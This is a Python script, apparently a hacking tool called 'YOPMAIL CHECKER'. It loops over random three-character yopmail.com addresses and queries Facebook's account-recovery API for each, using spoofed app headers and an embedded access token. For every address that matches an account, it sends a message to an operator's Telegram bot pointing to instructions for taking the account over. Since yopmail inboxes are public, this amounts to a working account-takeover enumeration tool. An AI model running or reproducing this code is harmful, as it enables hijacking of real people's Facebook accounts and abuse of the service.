import os, sys, requests, random, json, time, uuid
from concurrent.futures import ThreadPoolExecutor as r
from datetime import datetime

PINK = '\033[38;5;206m'
PURPLE = '\033[38;5;129m'
CYAN = '\033[38;5;51m'
GREEN = '\033[38;5;118m'
RED = '\033[38;5;196m'
GOLD = '\033[38;5;220m'
BLUE = '\033[38;5;33m'
WHITE = '\033[38;5;15m'
ORANGE = '\033[38;5;208m'
MAGENTA = '\033[38;5;201m'
RESET = '\033[0m'
BOLD = '\033[1m'
DIM = '\033[2m'
R = "\x1b[38;5;93m"


Logo = f"""
{R}⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠋⠁⠀⠀⠈⠉⠙⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
{R}⣿⣿⣿⣿⣿⣿⣿⣿⣿⡟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿
{R}⣿⣿⣿⣿⣿⣿⣿⣿⡟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⢻⣿⣿⣿⣿⣿⣿⣿
{R}⣿⣿⣿⣿⣿⣿⣿⡟⠀⠀⠀⠀⠀⢀⣠⣤⣤⣤⣤⣄⠀⠀⠀⠹⣿⣿⣿⣿⣿⣿
{R}⣿⣿⣿⣿⣿⣿⣿⠁⠀⠀⠀⠀⠾⣿⣿⣿⣿⠿⠛⠉⠀⠀⠀⠀⠘⣿⣿⣿⣿⣿
{R}⣿⣿⣿⣿⣿⣿⡏⠀⠀⠀⣤⣶⣤⣉⣿⣿⡯⣀⣴⣿⡗⠀⠀⠀⠀⣿⣿⣿⣿⣿
{R}⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⡈⠀⠀⠉⣿⣿⣶⡉⠀⠀⣀⡀⠀⠀⠀⢻⣿⣿⣿⣿
{R}⣿⣿⣿⣿⣿⣿⡇⠀⠀⠸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠇⠀⠀⠀⢸⣿⣿⣿⣿
{R}⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠉⢉⣽⣿⠿⣿⡿⢻⣯⡍⢁⠄⠀⠀⠀⣸⣿⣿⣿⣿
{R}⣿⣿⣿⣿⣿⣿⣿⡄⠀⠀⠐⡀⢉⠉⠀⠠⠀⢉⣉⠀⡜⠀⠀⠀⠀⣿⣿⣿⣿⣿
{R}⣿⣿⣿⣿⣿⣿⠿⠁⠀⠀⠀⠘⣤⣭⣟⠛⠛⣉⣁⡜⠀⠀⠀⠀⠀⠛⠿⣿⣿⣿
{R}⡿⠟⠛⠉⠉⠀⠀⠀⠀⠀⠀⠀⠈⢻⣿⡀⠀⣿⠏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠉

{WHITE}{BOLD}┌────────────────────────────────────────────────────┐{RESET}
{BLUE}{BOLD}│  {WHITE}NAME     {WHITE}»  {PINK}YOPMAIL CHECKER{PURPLE} v1.0{WHITE}              │{RESET}
{BLUE}{BOLD}│  {WHITE}STATUS   {WHITE}»  {GREEN}ACTIVE{RESET}{WHITE}                         │{RESET}
{BLUE}{BOLD}│  {WHITE}AUTHOR   {WHITE}»  {PINK}@aknfmw{RESET}{WHITE}                        │{RESET}
{BLUE}{BOLD}│  {WHITE}VERSION  {WHITE}»  {GOLD}LIGHT EDITION{RESET}{WHITE}                  │{RESET}
{BLUE}{BOLD}└────────────────────────────────────────────────────┘{RESET}
{ORANGE}{BOLD}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━{RESET}
"""

xp = f"{GREEN}{BOLD}[{WHITE}✦{GREEN}]{RESET} {WHITE}"
xpxx = f"{PINK}{BOLD}>{WHITE}>{PINK}>{RESET} {WHITE}"

def elia5():
    os.system('clear||cls')
    print(Logo)

elia5()
tok = input(f'{xp} {PINK}{BOLD}TOKEN BOT{RESET} {xpxx} ').strip()
iid = input(f'{xp} {PINK}{BOLD}USER ID{RESET} {xpxx} ').strip()
os.system('clear')
ee = 0
pp = 0

def log(email):
    global ee, pp, tok, iid
    try:
        headers = {
            'Host': 'b-graph.facebook.com',
            'Content-Type': 'application/x-www-form-urlencoded',
            'X-Fb-Request-Analytics-Tags': '{"network_tags":{"product":"350685531728","retry_attempt":"0"},"application_tags":"unknown"}',
            'Accept-Encoding': 'gzip',
            'X-Fb-Friendly-Name': 'accountRecoverySearch',
            'Authorization': 'OAuth null',
            'User-Agent': '[FBAN/FB4A;FBAV/417.0.0.33.65;FBBV/480086274;...]',
            'X-Fb-Sim-Hni': '41805',
            'X-Fb-Device-Group': '3338',
            'X-Fb-Connection-Quality': 'EXCELLENT',
            'X-Fb-Net-Hni': '41805',
            'X-Tigon-Is-Retry': 'False',
            'X-Fb-Connection-Type': 'WIFI',
            'Priority': 'u=3,i',
            'X-Fb-Http-Engine': 'Liger',
            'X-Fb-Client-Ip': 'True',
            'X-Fb-Server-Cluster': 'True',
        }

        data = f"q={email}&friend_name=&qs=&summary=true&device_id=d15ef240-9126-44ab-9574-049eb0802d8c&src=fb4a_account_recovery&machine_id=&sfdid=a6ca2f76-0995-4db7-9083-667fc42d836d&fdid=d15ef240-9126-44ab-9574-049eb0802d8c&sim_serials=%5B%5D&sms_retriever=false&cds_experiment_group=-1&oe_aa_experiment_group=-1&oe_aa_experiment_group_immediate_exposure=-1&shared_phone_test_group=&allowlist_email_exp_name=&shared_phone_exp_name=&shared_phone_cp_nonce_code=&shared_phone_number=&is_auto_search=false&is_feo2_api_level_enabled=false&is_sso_like_oauth_search=false&encrypted_msisdn=&locale=en_US&client_country_code=IQ&method=GET&fb_api_req_friendly_name=accountRecoverySearch&fb_api_caller_class=AccountSearchHelper&access_token=350685531728%7C62f8ce9f74b12f84c123cc23437a4a32"
        response = requests.post('https://b-graph.facebook.com/recover_accounts', headers=headers, data=data)
        
        if "network_info" in response.text:        
            os.system('clear')
            elia5()
            ee += 1
            
            print(f"""
{GREEN}{BOLD}┌────────────────────────────────────────────────────┐{RESET}
{GREEN}{BOLD}│  {WHITE}✓ HIT! {GREEN}FACEBOOK FOUND{RESET}                               │{RESET}
{GREEN}{BOLD}├────────────────────────────────────────────────────┤{RESET}
{GREEN}{BOLD}│  {WHITE}EMAIL    {WHITE}»  {PINK}{email}{RESET}
{GREEN}{BOLD}├────────────────────────────────────────────────────┤{RESET}
{GREEN}{BOLD}│  {WHITE}GOOD     {WHITE}»  {GREEN}{ee}{RESET}
{GREEN}{BOLD}│  {WHITE}BAD      {WHITE}»  {RED}{pp}{RESET}
{GREEN}{BOLD}└────────────────────────────────────────────────────┘{RESET}
{ORANGE}{BOLD}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━{RESET}
""")
            
            
            ff = f"""
<b>❖ FACEBOOK PS ⭐ </b>

<code>━━━━━━━[ Facebook ]━━━━━━━</code>
📧 <b>الايميل :</b> <code>{email}</code>

📎 <b>شرح فتح الحساب :</b> https://t.me/opruer

﴾ <i>py - • @aknfmw •</i> ﴿
"""
            requests.post(f'https://api.telegram.org/bot{tok}/sendMessage?chat_id={iid}&text={ff}&parse_mode=HTML')
            
        else:            
            os.system('clear')
            elia5()
            pp += 1
            
            print(f"""
{RED}{BOLD}┌────────────────────────────────────────────────────┐{RESET}
{RED}{BOLD}│  {WHITE}✗ MISS! {RED}NO ACCOUNT{RESET}                                  │{RESET}
{RED}{BOLD}├────────────────────────────────────────────────────┤{RESET}
{RED}{BOLD}│  {WHITE}EMAIL    {WHITE}»  {PINK}{email}{RESET}
{RED}{BOLD}├────────────────────────────────────────────────────┤{RESET}
{RED}{BOLD}│  {WHITE}GOOD     {WHITE}»  {GREEN}{ee}{RESET}
{RED}{BOLD}│  {WHITE}BAD      {WHITE}»  {RED}{pp}{RESET}
{RED}{BOLD}└────────────────────────────────────────────────────┘{RESET}
{ORANGE}{BOLD}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━{RESET}
""")
            
    except Exception as e:
        print(f"{RED}{BOLD}[!] ERROR: {e}{RESET}")

def elia10():
    while True:
        letters = 'abcdefghijklmnopqrstuvwxyz1234567890'
        elia = ''.join(random.choice(letters) for _ in range(3))
        email = f'{elia}@yopmail.com'
        log(email)

elia10()
